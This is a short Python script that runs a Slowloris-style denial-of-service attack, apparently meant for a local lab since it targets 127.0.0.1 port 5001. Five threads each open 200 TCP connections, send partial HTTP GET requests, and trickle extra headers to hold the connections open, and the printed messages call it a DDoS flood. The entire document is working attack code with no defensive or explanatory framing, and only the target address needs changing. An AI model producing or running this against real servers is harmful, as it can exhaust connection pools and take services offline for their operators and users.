import socket
import time
import random
import threading

target_ip = "127.0.0.1"
target_port = 5001

print(f"Starting Distributed Denial of Service (DDoS) flood against Port {target_port}...")
print("Simulating traffic from multiple threads...")

def flood():
    sockets = []
    # Open 200 connections per thread
    for _ in range(200):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((target_ip, target_port))
            s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 2000)).encode("utf-8"))
            sockets.append(s)
        except socket.error:
            break

    while True:
        for s in list(sockets):
            try:
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode("utf-8"))
            except socket.error:
                sockets.remove(s)
        time.sleep(10)

# Start 5 threads to mimic a distributed attack (5 * 200 = 1000 sockets)
threads = []
for _ in range(5):
    t = threading.Thread(target=flood)
    t.daemon = True
    threads.append(t)
    t.start()

try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    print("DDoS stopped.")
